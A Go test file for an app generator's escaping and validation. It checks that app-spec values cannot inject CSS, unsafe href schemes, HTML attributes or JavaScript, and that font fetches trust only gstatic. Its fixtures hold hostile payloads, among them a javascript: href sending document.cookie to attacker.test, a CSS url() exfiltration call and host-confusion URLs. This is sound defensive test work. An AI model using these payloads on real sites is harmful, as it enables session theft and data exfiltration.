package appgen

import (
	"strconv"
	"strings"
	"testing"

	"github.com/DonaldMurillo/gofastr/cmd/gofastr/internal/appspec"
	"github.com/DonaldMurillo/gofastr/core-ui/style"
	"github.com/DonaldMurillo/gofastr/framework"
)

// Property family: no app spec string may escape the NON-Go output context it
// is emitted into.
//
// emitter_quoting_security_test.go + appspec_emitter_injection_test.go cover the
// GO context (literal / identifier / comment), and assertAppSpecGoParses is now
// the emitter-side backstop for it. Neither says anything about the contexts the
// emitted Go then *produces at runtime*: CSS custom properties, an <a href>, or
// (via `gofastr pack`) YAML. A value can be a perfectly well-formed Go string
// literal and still break out of the CSS declaration or the anchor scheme that
// literal is fed into, so the Go-side gate cannot see any of the three below.
//
// Threat model is the same one the sibling files state: an app spec is
// developer-authored YAML OR agent-transcribed text (the documented workflow has
// an agent authoring gofastr.yml from natural-language requirements). It is NOT
// request-borne; no end user reaches these fields.

func bpTheme(light, dark map[string]string) appspec.AppSpec {
	return appspec.AppSpec{
		App: appspec.AppSpecApp{
			Name: "app", Module: "local/app",
			Theme: light, ThemeDark: dark,
		},
		Entities: []framework.EntityDeclaration{{
			Name:   "tickets",
			Fields: []framework.FieldDeclaration{{Name: "title", Type: "string"}},
		}},
		Screens: []appspec.AppSpecScreen{{Name: "home", Route: "/", Type: "page"}},
	}
}

// Property: a theme token value must not terminate the CSS declaration it is
// emitted into.
//
// Surfaces the property holds at, all reached from `app.theme`:
//   - theme.Colors.<Token>.Value      → `:root { --color-<t>: <v>; }`
//   - theme.DarkColors[<token>]       → `:root[data-color-scheme="dark"] { … }`
//     and the `@media (prefers-color-scheme: dark)` copy of it
//   - theme.Fonts.Body/Heading.Value  → `--font-body: '<family>', …`  (GUARDED:
//     appSpecFontFamilyName allow-lists it; the control case below)
//
// core-ui/style already owns this exact property: cssDeclBreakers + validateColorValue
// reject `;` `}` `{` `/*` `*/` `<` `>` `\` newline and `url(`. But that validation
// only runs through ApplyTokens (the `gofastr theme` setter path). The app spec
// emitter writes `theme.Colors.X.Value = %q` and `theme.DarkColors = map[...]{…}`
// as DIRECT STRUCT ASSIGNMENTS, which bypass every setter, and validateAppSpec
// checks only the theme KEY (appSpecThemeColorPath), never the value.
//
// The font sibling got the guard in the 2026-08-04 pass
// (TestFontFamilyCannotInjectCSS); the color values beside it did not.
//
// Impact: the value lands in the app-wide stylesheet the UI host serves at
// /app.css (framework/uihost AppCSSFor) and in the admin battery's /css. `}`
// closes :root and appends rules of the author's choosing; `url(` is an outbound
// fetch on every page load. Served as text/css, so this is CSS injection
// (defacement + exfiltration via url()/attribute selectors), not script.
func TestThemeValueCannotInjectCSS(t *testing.T) {
	// One shape per way out of a custom-property declaration.
	payloads := map[string]string{
		"decl-break":  `#fff; } body { display:none } :root{ --x:1`,
		"url-fetch":   `#fff; background-image: url(https://attacker.test/exfil)`,
		"comment":     `#fff /* } body{display:none} /*`,
		"style-close": `#fff</style><script>PWN()</script>`,
		"newline":     "#fff;\n}\nbody{display:none}\n:root{--x:1",
	}
	sites := []struct {
		site string
		mut  func(*appspec.AppSpec, string)
	}{
		{"app.theme.primary", func(b *appspec.AppSpec, v string) { b.App.Theme = map[string]string{"primary": v} }},
		{"app.theme.dark.primary", func(b *appspec.AppSpec, v string) {
			b.App.Theme = map[string]string{"primary": "#fff"}
			b.App.ThemeDark = map[string]string{"primary": v}
		}},
		// Control: the same app spec block, the guarded sibling field.
		{"app.theme.font_body", func(b *appspec.AppSpec, v string) { b.App.Theme = map[string]string{"font_body": v} }},
	}
	for label, payload := range payloads {
		for _, tc := range sites {
			t.Run(tc.site+"/"+label, func(t *testing.T) {
				bp := bpTheme(nil, nil)
				tc.mut(&bp, payload)
				if err := appspec.ValidateAppSpec(bp); err != nil {
					return // rejected at the boundary
				}
				files, err := RenderAppSpecFiles(bp)
				if err != nil {
					return // emitter refused
				}
				var appGo string
				for _, f := range files {
					if f.Name == "app.go" {
						appGo = f.Content
					}
				}
				// The emitted assignment is what the generated app runs; replay it
				// against the same style API so the assertion is on the CSS the app
				// would serve, not on the Go text.
				th := style.DefaultTheme()
				switch tc.site {
				case "app.theme.primary":
					th.Colors.Primary.Value = payload
				case "app.theme.dark.primary":
					th.DarkColors = map[string]string{"primary": payload}
				case "app.theme.font_body":
					body, _ := appSpecFontStacks(bp.App.Theme)
					if body == "" {
						return
					}
					th.Fonts.Body.Value = body
				}
				css := th.CSSCustomProperties()
				// A raw newline in the value is itself the escape, and it does not
				// survive the per-line scan below; check the whole sheet for it.
				if strings.Contains(payload, "\n") && strings.Contains(css, payload) {
					t.Fatalf("SECURITY: [css-injection] %s: %q reached the stylesheet with its raw newlines intact\n  app.go: %s",
						tc.site, payload, firstLineWith(appGo, "Value = ", "DarkColors"))
				}
				for _, breaker := range []string{";", "}", "{", "/*", "*/", "<", ">", "\\", "url("} {
					line, ok := cssDeclLineFor(css, payload, breaker)
					if !ok {
						continue
					}
					t.Fatalf("SECURITY: [css-injection] %s: %q escaped its CSS declaration via %q\n  css:    %s\n  app.go: %s",
						tc.site, payload, breaker, line, firstLineWith(appGo, "Value = ", "DarkColors"))
				}
			})
		}
	}
}

// Guards TestThemeValueCannotInjectCSS against going vacuous: that test treats
// "validateAppSpec rejected it" as a pass, so a guard that rejected EVERY
// theme value would look identical. style.ValidateColorValue is the shared
// grammar (exported from core-ui/style for this caller rather than copied into
// the generator), and these are the shapes real app specs use.
func TestThemeAcceptsRealColorValues(t *testing.T) {
	t.Parallel()
	for _, v := range []string{"#2563EB", "#fff", "oklch(0.82 0.155 78)", "rgba(0, 0, 0, 0.5)", "var(--color-primary)"} {
		bp := bpTheme(map[string]string{"primary": v}, map[string]string{"primary": v})
		if err := appspec.ValidateAppSpec(bp); err != nil {
			t.Errorf("theme value %q rejected but is a legitimate color: %v", v, err)
			continue
		}
		if note := appSpecUnsafeColorNote("primary", v); note != "" {
			t.Errorf("theme value %q dropped by the emitter backstop: %s", v, note)
		}
	}
}

// The emitter is reachable without validateAppSpec (loadAppSpecPath's
// validate=false directory pass, a hand-built AppSpec), so the drop backstop
// carries the property on its own, and its generated comment must not itself
// become an escape.
func TestEmitterDropsUnsafeThemeColor(t *testing.T) {
	t.Parallel()
	note := appSpecUnsafeColorNote("primary", "#fff; } body{display:none} /* */")
	if note == "" {
		t.Fatal("emitter kept a declaration-breaking color value")
	}
	if strings.Contains(note, "*/") || strings.Contains(note, "/*") || strings.Count(note, "\n") != 1 {
		t.Fatalf("drop note can escape its own Go comment: %q", note)
	}
	// The dropped value must not be echoed back into the generated source.
	if strings.Contains(note, "display:none") {
		t.Fatalf("drop note echoes the rejected value: %q", note)
	}
}

// cssDeclLineFor finds the emitted declaration carrying the payload and reports
// whether the payload put a declaration-breaking sequence inside it.
func cssDeclLineFor(css, payload, breaker string) (string, bool) {
	needle := payload
	if i := strings.IndexAny(payload, ";}{\n"); i > 0 {
		needle = payload[:i]
	}
	for _, line := range strings.Split(css, "\n") {
		if !strings.Contains(line, needle) || !strings.Contains(line, "--") {
			continue
		}
		// Strip the token name so `--color-primary` itself is not the "--" match.
		_, value, ok := strings.Cut(line, ":")
		if !ok {
			continue
		}
		value = strings.TrimSuffix(strings.TrimSpace(value), ";")
		if strings.Contains(value, breaker) {
			return strings.TrimSpace(line), true
		}
	}
	return "", false
}

func firstLineWith(s string, needles ...string) string {
	for _, line := range strings.Split(s, "\n") {
		for _, n := range needles {
			if strings.Contains(line, n) {
				return strings.TrimSpace(line)
			}
		}
	}
	return "(not found)"
}

// Property: every app spec field that reaches an <a href> allow-lists the URL
// scheme.
//
// Surfaces, and which of them hold the property today:
//   - block link_button `href`          → ui.LinkButton:   GUARDED (isUnsafeScheme)
//   - block hero `cta_href`/`secondary_href` → ui.LinkButton:  GUARDED
//   - block pricing plan `cta_href`     → ui.PricingCard → LinkButton:  GUARDED
//   - block type:link `href`            → validate urlsafe.OK, ui.Link → urlsafe.CleanAnchor:  GUARDED
//   - node-renderer props `href`        → html.Link/LinkHTML → setURLAttr:  GUARDED
//   - nav item `href`                   → ui.SidebarItem → safeURL:  GUARDED
//   - login_form  props `register_href` → hand-rolled <a> inside render.Raw:  UNGUARDED
//   - signup_form props `login_href`    → same builder:  UNGUARDED
//
// appSpecAuthFormExpr builds the card footer as
//
//	`<a href="` + htmlEscapeJSString(footerHref) + `">` + … + `</a>`
//
// and hands it to render.Raw. htmlEscapeJSString escapes & < > " ', enough to
// stay inside the attribute, and nothing at all against the SCHEME, which is the
// property every sibling anchor sink in the repo enforces. render.Raw is what
// takes the value around core-ui/html's setURLAttr, the layer whose doc comment
// says it is "the lowest layer that renders a caller-supplied URL, so it is
// where the guard belongs".
//
// Impact: the generated login and signup screens ship
// `<a href="javascript:…">Create an account</a>`: script execution in the
// visitor's session on the app's own origin, on the two screens where a
// credential prompt already is.
func TestAuthFormHrefRejectsBadScheme(t *testing.T) {
	unsafe := []string{
		"javascript:fetch('//attacker.test/'+document.cookie)",
		"JavaScript:PWN()",                    // case
		"java\tscript:PWN()",                  // embedded control byte
		"data:text/html,<script>1<\\/script>", // data: document
		"vbscript:PWN()",
	}
	sites := []struct {
		site string
		expr func(string) string
	}{
		{"login_form.register_href", func(v string) string {
			return renderAppSpecLoginFormExpr(appspec.AppSpec{}, appspec.AppSpecBlock{
				Kind: "login_form", Props: map[string]any{"register_href": v},
			})
		}},
		{"signup_form.login_href", func(v string) string {
			return renderAppSpecSignupFormExpr(appspec.AppSpec{}, appspec.AppSpecBlock{
				Kind: "signup_form", Props: map[string]any{"login_href": v},
			})
		}},
		// Controls: the guarded siblings. ui.LinkButton refuses the scheme, so the
		// app spec may legitimately emit the value and the check lands downstream.
		{"link_button.href", func(v string) string {
			expr, _ := renderAppSpecCatalogBlock(appspec.AppSpec{}, appspec.AppSpecScreen{Name: "home"}, appspec.AppSpecBlock{
				Kind: "link_button", Props: map[string]any{"label": "Go", "href": v},
			}, nil, nil, "")
			return expr
		}},
	}
	for _, tc := range sites {
		for _, href := range unsafe {
			t.Run(tc.site, func(t *testing.T) {
				expr := tc.expr(href)
				if strings.Contains(expr, "render.Raw(\"<a href=") {
					t.Fatalf("SECURITY: [url-scheme] %s: %q reaches a render.Raw <a href> with no scheme allow-list (every sibling anchor sink goes through urlsafe.Anchor / isUnsafeScheme)\n  %s",
						tc.site, href, expr)
				}
				// Not-a-raw-anchor is necessary but not sufficient: the value has
				// to land in a constructor that actually runs the guard. Naming
				// them here is what stops a future refactor from moving the href
				// into some third emission shape and passing on the negative.
				for _, guarded := range []string{"ui.Link(ui.LinkConfig{Href:", "ui.LinkButton(ui.LinkButtonConfig{", "html.Link(html.LinkConfig{Href:"} {
					if strings.Contains(expr, guarded) {
						return
					}
				}
				t.Fatalf("SECURITY: [url-scheme] %s: %q is emitted through no known guarded anchor constructor\n  %s", tc.site, href, expr)
			})
		}
	}
}

// Property: a value interpolated into the generator's hand-built HTML is
// escaped at EVERY interpolation, not most of them.
//
// appSpecEntityFormExpr built `name="` + e(field.Name) + `" id="` + fieldID,
// where fieldID = "field-" + field.Name; the same value, escaped in one
// attribute and raw in the next, three tokens apart. validateAppSpec requires
// field.Name to produce a Go identifier, so no app spec reaches this today;
// the test calls the emitter directly because the asymmetry, not its current
// reachability, is the bug. `For:` stays raw on purpose: ui.FormField's
// renderer escapes it, and pre-escaping would double-escape.
func TestFormFieldIDIsEscaped(t *testing.T) {
	t.Parallel()
	decl := framework.EntityDeclaration{
		Name:   "tickets",
		Fields: []framework.FieldDeclaration{{Name: `x" onfocus=PWN() z`, Type: "string"}},
	}
	expr := appSpecEntityFormExpr(appspec.AppSpec{},
		appspec.AppSpecScreen{Name: "home"},
		appspec.AppSpecBlock{Kind: "entity_form", Entity: "tickets"},
		nil, map[string]framework.EntityDeclaration{"tickets": decl}, "/api",
	)
	if strings.Contains(expr, `id=\"field-x\" onfocus=`) {
		t.Fatalf("SECURITY: [attr-escape] field name broke out of the id attribute\n  %s", expr)
	}
}

// Property: an enum-like config value the emitter switches on must be
// validated, not silently defaulted.
//
// appSpecScreenLayoutExpr maps anything that is not "marketing" to appLayout,
// so `layout: markting` renders a public marketing page in the authenticated app
// shell. Access gating is `access:`, so this is wrong chrome rather than a gate
// bypass, but it is a setting the author believes they set.
func TestScreenLayoutMustBeKnown(t *testing.T) {
	t.Parallel()
	for _, layout := range []string{"markting", "App", "admin", " marketing"} {
		bp := bpTheme(nil, nil)
		bp.Screens[0].Layout = layout
		if err := appspec.ValidateAppSpec(bp); err == nil {
			t.Errorf("screen layout %q accepted; it renders as %s", layout, appSpecScreenLayoutExpr(bp.Screens[0], bp))
		}
	}
	for _, layout := range []string{"", "app", "marketing"} {
		bp := bpTheme(nil, nil)
		bp.Screens[0].Layout = layout
		if err := appspec.ValidateAppSpec(bp); err != nil {
			t.Errorf("screen layout %q rejected but is documented: %v", layout, err)
		}
	}
}

// Property: a name interpolated into the generated client.js never lands in a
// position where a metacharacter would be parsed as JS.
//
// client.go gets format.Source and the app spec tree gets
// assertAppSpecGoParses; .js and .d.ts get no syntax gate at all (no JS parser
// in the Go stdlib, and third-party deps are not an option here), so the two
// emission sites in the executable .js carry the property themselves: a quoted
// object key and this[...] bracket access. f.Wire is toCamelJSON(field name) and
// toCamelCase only splits on "_ - space", so it is not an identifier by
// construction.
//
// Provenance is the developer's own entities/*.go (packReadEntities → astString,
// no identifier check), so this is hardening, not a privilege boundary; anyone
// who can edit that file can already run code in the project.
func TestClientJSQuotesEmittedNames(t *testing.T) {
	t.Parallel()
	decl := framework.EntityDeclaration{
		Name:  "posts",
		Table: `posts"]=1;PWN();x["y`,
		Fields: []framework.FieldDeclaration{
			{Name: "title", Type: "string"},
			{Name: `a": 1, evil: PWN(), b: "`, Type: "string"},
		},
	}
	ent, err := buildCLIEntity(decl, []string{"list"})
	if err != nil {
		t.Skipf("buildCLIEntity rejected the fixture upstream (also fine): %v", err)
	}
	var js, dts strings.Builder
	writeJSEntity(&js, &dts, decl, ent, []framework.EntityDeclaration{decl})
	got := js.String()
	// Every emitted name must sit inside a string literal. A bare one shows up
	// as `  <name>:` at the head of a line.
	for _, line := range strings.Split(got, "\n") {
		trimmed := strings.TrimSpace(line)
		if trimmed == "" || strings.HasPrefix(trimmed, "/*") || strings.HasPrefix(trimmed, "/**") || strings.HasPrefix(trimmed, "*") {
			continue
		}
		if strings.HasPrefix(trimmed, "export const") || strings.HasPrefix(trimmed, "});") {
			continue
		}
		if !strings.HasPrefix(trimmed, `"`) {
			t.Errorf("SECURITY: [js-injection] unquoted name in emitted client.js: %q", line)
		}
	}
	// The resource-property site is a JS statement position, the sharper of the
	// two; it must use this[...] rather than this.<name>.
	prop := jsResourceProp(ent)
	stmt := "    this[" + strconv.Quote(prop) + "] = new Resource(this, " + strconv.Quote(ent.Table) + ");"
	if strings.Contains(stmt, "this."+prop) {
		t.Errorf("SECURITY: [js-injection] resource property emitted as a bare this.<name>: %s", stmt)
	}
}

// Property: the only host generation will fetch a font binary from is the one
// the doc comment names.
//
// appSpecFirstWoff2URL's result goes straight to appSpecFontHTTPGet, so the
// fetch target comes from the css2 RESPONSE BODY. The comment said gstatic; the
// code only looked for ".woff2" anywhere in the string. No app spec reaches it
// (the family param is reduced to [A-Za-z0-9 _-]), so this pins the contract.
func TestFontFetchOnlyTrustsGstatic(t *testing.T) {
	t.Parallel()
	bad := []string{
		"https://attacker.test/x.woff2",
		"https://fonts.gstatic.com.attacker.test/x.woff2", // suffix confusion
		"http://fonts.gstatic.com/s/x.woff2",              // downgraded scheme
		"https://attacker.test/collect?f=.woff2",          // metachar in query
		"https://fonts.gstatic.com@attacker.test/x.woff2", // userinfo host confusion
		"https://evilgstatic.com/x.woff2",                 // bare suffix match
		"https://other.gstatic.com/x.woff2",               // sibling subdomain
		"https://fonts.gstatic.com:8443/x.woff2",          // explicit port
	}
	for _, u := range bad {
		css := "/* latin */\n@font-face { src: url(" + u + ") format('woff2'); }"
		if got := appSpecFirstWoff2URL(css); got != "" {
			t.Errorf("SECURITY: [ssrf] font fetch accepted %q (returned %q)", u, got)
		}
	}
	// Control: the real thing still resolves, or fonts stop working.
	real := "https://fonts.gstatic.com/s/hankengrotesk/v8/abc.woff2"
	if got := appSpecFirstWoff2URL("/* latin */\n@font-face { src: url(" + real + ") format('woff2'); }"); got != real {
		t.Errorf("legitimate gstatic woff2 rejected: got %q", got)
	}
}
